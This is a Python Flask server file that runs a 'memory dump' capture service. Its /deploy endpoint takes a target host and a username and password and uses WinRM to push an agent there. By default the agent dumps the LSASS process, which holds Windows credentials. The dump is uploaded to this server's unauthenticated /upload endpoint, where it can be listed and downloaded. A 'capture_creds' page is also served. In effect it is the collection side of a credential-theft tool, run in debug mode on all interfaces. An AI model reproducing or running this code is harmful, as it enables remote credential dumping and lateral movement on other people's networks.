from __future__ import annotations

import os
from datetime import datetime
from pathlib import Path
from typing import Optional

from flask import Flask, jsonify, request, send_from_directory, abort


BASE_DIR = Path(__file__).parent.resolve()
UPLOAD_DIR = BASE_DIR / "memory_dumps"


def ensure_dirs() -> None:
    UPLOAD_DIR.mkdir(parents=True, exist_ok=True)


def build_app() -> Flask:
    ensure_dirs()
    app = Flask(__name__)

    @app.get("/")
    def index():
        # Serve the simple web UI shipped as a static file in repo root
        return send_from_directory(BASE_DIR, "index.html")

    # Capture flow pages
    @app.get("/capture")
    @app.get("/capture/")
    def capture_root():
        return send_from_directory(BASE_DIR, "capture_target.html")

    @app.get("/capture/target")
    def capture_target():
        return send_from_directory(BASE_DIR, "capture_target.html")

    @app.get("/capture/creds")
    def capture_creds():
        return send_from_directory(BASE_DIR, "capture_creds.html")

    @app.get("/dumps")
    def list_dumps():
        ensure_dirs()
        items = []
        for p in sorted(UPLOAD_DIR.glob("*")):
            if p.is_file():
                stat = p.stat()
                items.append(
                    {
                        "name": p.name,
                        "size": stat.st_size,
                        "modified": datetime.fromtimestamp(stat.st_mtime).isoformat(),
                    }
                )
        return jsonify(items)

    @app.get("/download/<path:filename>")
    def download_dump(filename: str):
        safe = _safe_join(filename)
        if not safe or not (UPLOAD_DIR / safe).exists():
            abort(404)
        return send_from_directory(UPLOAD_DIR, safe, as_attachment=True)

    @app.post("/upload")
    def upload_dump():
        ensure_dirs()

        # Determine filename via header, query, or default timestamp
        provided_name: Optional[str] = (
            request.headers.get("X-File-Name")
            or request.args.get("filename")
            or request.args.get("name")
        )
        filename = _sanitize_filename(provided_name) if provided_name else None

        # 1) Multipart form upload (e.g., with curl -F or from HTML forms)
        if request.content_type and request.content_type.startswith("multipart/form-data"):
            if "file" not in request.files:
                return jsonify({"error": "missing form field 'file'"}), 400
            f = request.files["file"]
            final_name = filename or (datetime.utcnow().strftime("%Y%m%d_%H%M%S") + (os.path.splitext(f.filename)[1] or ".dmp"))
            dest = UPLOAD_DIR / final_name
            f.save(dest)
            return jsonify({"status": "ok", "stored_as": final_name})

        # 2) Raw stream upload (e.g., PowerShell Invoke-WebRequest -InFile)
        final_name = filename or (datetime.utcnow().strftime("%Y%m%d_%H%M%S") + ".dmp")
        dest = UPLOAD_DIR / final_name
        with dest.open("wb") as fh:
            # Stream in chunks to avoid loading the whole file in memory
            chunk = request.stream.read(1024 * 1024)
            total = 0
            while chunk:
                fh.write(chunk)
                total += len(chunk)
                chunk = request.stream.read(1024 * 1024)

        return jsonify({"status": "ok", "stored_as": final_name, "size": total})

    @app.post("/deploy")
    def deploy_winrm():
        # Deploy agent to remote host and initiate capture via WinRM
        # Try package-style import first; fall back to local module
        try:
            from . import deploy_winrm as _deployer  # type: ignore
        except Exception:
            import deploy_winrm as _deployer  # type: ignore

        data = request.get_json(silent=True) or {}
        host = (data.get("host") or "").strip()
        username = (data.get("username") or "").strip()
        password = data.get("password")
        process_name = (data.get("process") or "lsass").strip() or "lsass"
        # Allow client to pass a resolvable capture server URL; otherwise derive from our host
        server_url = (data.get("server_url") or "").strip()
        if not server_url:
            server_url = request.host_url.rstrip("/") + "/upload"

        # Optional WinRM options
        use_https = bool(data.get("use_https") or False)
        port = data.get("port")
        transport = (data.get("transport") or "ntlm").strip() or "ntlm"
        verify = bool(data.get("verify") or False)

        if not host:
            return jsonify({"error": "host is required"}), 400
        if not username or not password:
            return jsonify({"error": "username and password are required"}), 400

        try:
            result = _deployer.deploy_and_capture_winrm(
                host=host,
                username=username,
                password=password,
                server_upload_url=server_url,
                process_name=process_name,
                use_https=use_https,
                port=port,
                transport=transport,
                verify=verify,
            )
        except Exception as e:
            return jsonify({"error": str(e)}), 500

        return jsonify({
            "status": "ok" if result.get("ok") else "failed",
            "host": host,
            "exit_status": result.get("exit_status"),
            "stdout": result.get("stdout"),
            "stderr": result.get("stderr"),
            "message": "Capture initiated via WinRM; agent uploads to server." if result.get("ok") else "Capture failed to start.",
        })

    return app


def _sanitize_filename(name: str) -> str:
    # Basic sanitization to avoid path traversal or illegal characters
    name = os.path.basename(name)
    # Strip common dangerous characters
    return "".join(c for c in name if c.isalnum() or c in ("-", "_", ".")) or "upload.dmp"


def _safe_join(name: str) -> Optional[str]:
    # Ensure resolved path stays within UPLOAD_DIR
    name = os.path.normpath(name)
    if name.startswith("..") or os.path.isabs(name):
        return None
    return name


if __name__ == "__main__":
    app = build_app()
    # Note: For production, run behind a proper WSGI server with TLS termination.
    app.run(host="0.0.0.0", port=5000, debug=True)
